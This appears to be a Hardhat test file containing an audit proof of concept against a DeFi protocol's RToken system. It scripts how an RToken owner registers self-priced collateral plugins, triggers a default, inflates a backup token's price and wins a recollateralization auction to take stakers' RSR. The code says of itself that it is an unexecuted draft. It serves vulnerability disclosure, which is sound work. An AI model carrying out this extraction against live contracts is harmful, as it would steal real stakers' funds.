import { loadFixture } from '@nomicfoundation/hardhat-network-helpers'
import { SignerWithAddress } from '@nomiclabs/hardhat-ethers/signers'
import { expect } from 'chai'
import { ethers } from 'hardhat'
import { BigNumber, ContractFactory } from 'ethers'
import { bn, fp } from '../common/numbers'
import { CollateralStatus, ZERO_ADDRESS } from '../common/constants'
import {
  ERC20Mock,
  EvilCollateral,
  TestIAssetRegistry,
  TestIBackingManager,
  TestIBasketHandler,
  TestIRToken,
  TestIStRSR,
  DutchTrade,
} from '../typechain'
import { defaultFixture, IMPLEMENTATION, Implementation } from './fixtures'

/**
 * PROOF OF CONCEPT
 * -----------------
 * Hypothesis under test: a permissionless RToken creator who does NOT configure
 * (or is not subject to) an AssetPluginRegistry can:
 *   1. Attract real RSR stake into their own StRSR pool.
 *   2. Cause their own basket collateral to default.
 *   3. Register a self-controlled "backup" collateral plugin with an inflated,
 *      self-reported price.
 *   4. Win the resulting BackingManager recollateralization auction by paying
 *      with that backup token (freely mintable, real economic value ~0),
 *      while receiving real, staker-contributed RSR.
 *
 * This reuses `defaultFixture`, which (like production `DeployerP1.deploy()`
 * calls that omit `registries.assetPluginRegistry`) deploys with
 * `assetPluginRegistry: ZERO_ADDRESS` -- i.e. the registry gate is unset,
 * exactly the precondition this attack requires.
 *
 * NOTE: this file has been written against the bundled rc-4.2.0 source and
 * mirrors the patterns used elsewhere in this test suite (Deployer.test.ts,
 * Recollateralization.test.ts, ZZStRSR.test.ts). It has not been executed in
 * this sandbox (no network access / node_modules were available to install
 * and run `yarn hardhat test` here) -- treat it as a draft to run and debug
 * against the real repo, not as a confirmed-passing result.
 */

const describeP1 = IMPLEMENTATION == Implementation.P1 ? describe : describe.skip

describeP1('PoC: malicious RToken owner extracts staker RSR #slow', () => {
  let owner: SignerWithAddress // acts as the RToken's attacker-owner/governance in this fixture
  let staker: SignerWithAddress // an honest, independent RSR staker
  let attacker: SignerWithAddress // the address that actually places the winning auction bid

  let rsr: ERC20Mock
  let assetRegistry: TestIAssetRegistry
  let backingManager: TestIBackingManager
  let basketHandler: TestIBasketHandler
  let rToken: TestIRToken
  let stRSR: TestIStRSR

  // Original ("good-looking") basket collateral. Per the hypothesis this is
  // ALSO an attacker-controlled plugin (the attacker both attracts stake
  // against it *and* later reports its default) -- so, like evilColl, this
  // is EvilCollateral rather than a real audited plugin. Using a real
  // FiatCollateral here previously caused two problems: (1) its own honest
  // peg-check logic requires fighting oracle/timeout mechanics to simulate
  // default, and (2) even once DISABLED, its price decays slowly toward
  // zero rather than instantly, so nextTradePair() kept preferring to sell
  // its still-valuable surplus over ever touching RSR.
  let goodToken: ERC20Mock
  let goodColl: EvilCollateral

  // Attacker-controlled backup collateral: a minimal, fully self-reporting
  // ICollateral implementation (see contracts/plugins/mocks/EvilCollateral.sol)
  // standing in for the attacker's own custom plugin -- deliberately NOT a
  // variant of an audited collateral plugin, since those plugins' own
  // peg-deviation logic would (correctly) catch an inflated price.
  let evilToken: ERC20Mock
  let evilColl: EvilCollateral

  const STAKE_AMOUNT = fp('100000') // 100,000 RSR
  const ISSUE_AMOUNT = fp('1000000') // 1,000,000 RTKN backed 1:1 by goodToken

  beforeEach(async () => {
    // `defaultFixture` internally does `const owner = signers[0]` and grants
    // OWNER on that exact account -- so we must bind to signers[0] here too,
    // not skip it, or every governance-gated call below reverts with
    // "governance only".
    ;[owner, staker, attacker] = await ethers.getSigners()

    const fixture = await loadFixture(defaultFixture)
    rsr = fixture.rsr
    assetRegistry = fixture.assetRegistry
    backingManager = fixture.backingManager
    basketHandler = fixture.basketHandler
    rToken = fixture.rToken
    stRSR = fixture.stRSR

    // === Step 1: attacker builds the "legitimate-looking" primary collateral ===
    const ERC20Factory: ContractFactory = await ethers.getContractFactory('ERC20Mock')
    goodToken = <ERC20Mock>await ERC20Factory.deploy('Good Token', 'GOOD')

    const EvilCollFactory: ContractFactory = await ethers.getContractFactory(
      'EvilCollateral'
    )
    goodColl = <EvilCollateral>(
      await EvilCollFactory.deploy(
        goodToken.address,
        ethers.utils.formatBytes32String('USD'),
        fp('1e6')
      )
    )
    // Starts SOUND, priced at a believable $1 -- set in the constructor.

    // Attacker (holding OWNER role on their own instance -- granted by
    // DeployerP1.deploy()) registers + configures their own basket.
    // registries.assetPluginRegistry was ZERO_ADDRESS at deploy time, so this
    // register() call never consults AssetPluginRegistry.isValidAsset().
    await assetRegistry.connect(owner).register(goodColl.address)
    await basketHandler
      .connect(owner)
      .setPrimeBasket([goodToken.address], [fp('1')])
    await basketHandler.connect(owner).refreshBasket()

    // === Step 2: attacker builds the worthless backup collateral in advance ===
    evilToken = <ERC20Mock>await ERC20Factory.deploy('Evil Backup Token', 'EVIL')
    evilColl = <EvilCollateral>(
      await EvilCollFactory.deploy(
        evilToken.address,
        ethers.utils.formatBytes32String('USD'),
        fp('1e6')
      )
    )
    // Starts SOUND, priced at a believable $1 -- set in the constructor.
    // register() only requires status() == SOUND at this moment, which this
    // trivially satisfies; nothing about the eventual $1000 self-quote is
    // checked until the attacker chooses to set it, later, at its leisure.
    await assetRegistry.connect(owner).register(evilColl.address)
    await basketHandler
      .connect(owner)
      .setBackupConfig(ethers.utils.formatBytes32String('USD'), 1, [evilToken.address])

    // === Step 3: an independent staker provides real over-collateralization ===
    await rsr.connect(owner).mint(staker.address, STAKE_AMOUNT)
    await rsr.connect(staker).approve(stRSR.address, STAKE_AMOUNT)
    await stRSR.connect(staker).stake(STAKE_AMOUNT)

    // === Step 4: RToken gets issued against the "good" collateral ===
    await goodToken.connect(owner).mint(owner.address, ISSUE_AMOUNT)
    await goodToken.connect(owner).approve(rToken.address, ISSUE_AMOUNT)
    await rToken.connect(owner).issue(ISSUE_AMOUNT)
  })

  it('lets the attacker convert staker RSR into real value using a self-priced worthless token', async () => {
    const stRSRRateBefore = await stRSR.exchangeRate()
    const attackerRsrBefore: BigNumber = await rsr.balanceOf(attacker.address)

    // === Step 5: attacker triggers default of their own primary collateral ===
    // Per the hypothesis, this is the attacker's own plugin "reporting a
    // default" on command -- not an honest oracle crash. Also zero the
    // reported price: nextTradePair() skips any surplus asset whose high
    // price is 0 ("skip over worthless assets"), which is what forces the
    // recollateralization trade onto RSR instead of the (still large,
    // physically-held) goodToken pile. A merely-depegged-but-nonzero price
    // here would make BackingManager dump goodToken for evilToken first and
    // never touch RSR at all -- which is in fact what happened before this
    // fix, and is itself a useful finding about the ordering of defenses.
    await goodColl.setStatus(CollateralStatus.DISABLED)
    await goodColl.setPrice(0, 0)
    expect(await goodColl.status()).to.equal(CollateralStatus.DISABLED)

    // === Step 6: meanwhile, right before the auction, inflate the backup price ===
    // This is the step the hypothesis identifies as the extraction lever: the
    // same self-reported price (a) inflates the apparent UoA deficit that
    // nextTradePair() computes, driving BackingManager to sell more RSR, and
    // (b) shrinks TradeLib's computed req.minBuyAmount, i.e. the real quantity
    // of (freely mintable) evilToken the attacker must hand over to win it.
    await evilColl.setPrice(fp('1000'), fp('1000')) // self-reports $1000/evilToken
    expect(await evilColl.status()).to.equal(CollateralStatus.SOUND) // unchanged -- no honesty check exists

    // Basket switches away from the defaulted collateral to the backup
    await basketHandler.refreshBasket()

    // basketHandler.isReady() requires status()==SOUND *and* `warmupPeriod`
    // elapsed since lastStatusTimestamp -- which only updates when
    // trackStatus() runs (called inside assetRegistry.refresh()). Mirrors
    // the pattern used elsewhere in this suite (fixtures.ts ~L728).
    await assetRegistry.refresh()
    await ethers.provider.send('evm_increaseTime', [61]) // warmupPeriod = 60s in defaultFixture
    await ethers.provider.send('evm_mine', [])
    expect(await basketHandler.isReady()).to.equal(true)

    // === Step 7: BackingManager tries to recollateralize, seizing RSR ===
    const TradeKindDutch = 0 // TradeKind.DUTCH_AUCTION (IBroker.sol: DUTCH_AUCTION=0, BATCH_AUCTION=1)
    await backingManager.rebalance(TradeKindDutch)

    const tradeAddr = await backingManager.trades(rsr.address)
    expect(tradeAddr).to.not.equal(ZERO_ADDRESS) // an open RSR-selling auction exists
    const trade = <DutchTrade>await ethers.getContractAt('DutchTrade', tradeAddr)

    // StRSR's real RSR was in fact seized to fund this auction
    const stRSRRateAfterSeizure = await stRSR.exchangeRate()
    expect(stRSRRateAfterSeizure).to.be.lt(stRSRRateBefore)

    // === Step 8: attacker waits for the Dutch auction to decay, then bids ===
    // Mint just enough evilToken (economically worthless, freely mintable) to
    // cover whatever bidAmount() demands at this price point, and win the RSR.
    // dutchAuctionLength = 1800s in this fixture; land comfortably inside the
    // auction window (in the last-5% constant "worstPrice" segment) rather
    // than right at the 1800s boundary, to avoid a flaky "auction over".
    await ethers.provider.send('evm_increaseTime', [1750])
    await ethers.provider.send('evm_mine', [])

    const amountIn = await trade.bidAmount(await ethers.provider
      .getBlock('latest')
      .then((b) => b.timestamp))
    await evilToken.connect(attacker).mint(attacker.address, amountIn)
    await evilToken.connect(attacker).approve(trade.address, amountIn)
    await trade.connect(attacker).bid()

    const attackerRsrAfter: BigNumber = await rsr.balanceOf(attacker.address)
    const stRSRRateAfter = await stRSR.exchangeRate()

    // === The two assertions the hypothesis needs to hold ===
    expect(attackerRsrAfter).to.be.gt(attackerRsrBefore) // attacker walks away with real RSR
    expect(stRSRRateAfter).to.be.lt(stRSRRateBefore) // ...paid for by a real loss to stakers

    // Open question the PoC does not yet resolve (see audit note, Section 7):
    // whether `amountIn` (what the attacker actually paid, in evilToken) has
    // any real market value at all -- here it is definitionally zero since
    // evilToken is freely mintable, but a stricter PoC should also show that
    // `maxTradeVolume`/`minTradeVolume`/`isEnoughToSell` bounds don't choke
    // the attack off at realistic basket sizes, and should account for the
    // attacker's gas + setup cost against the RSR actually captured.
  })
})
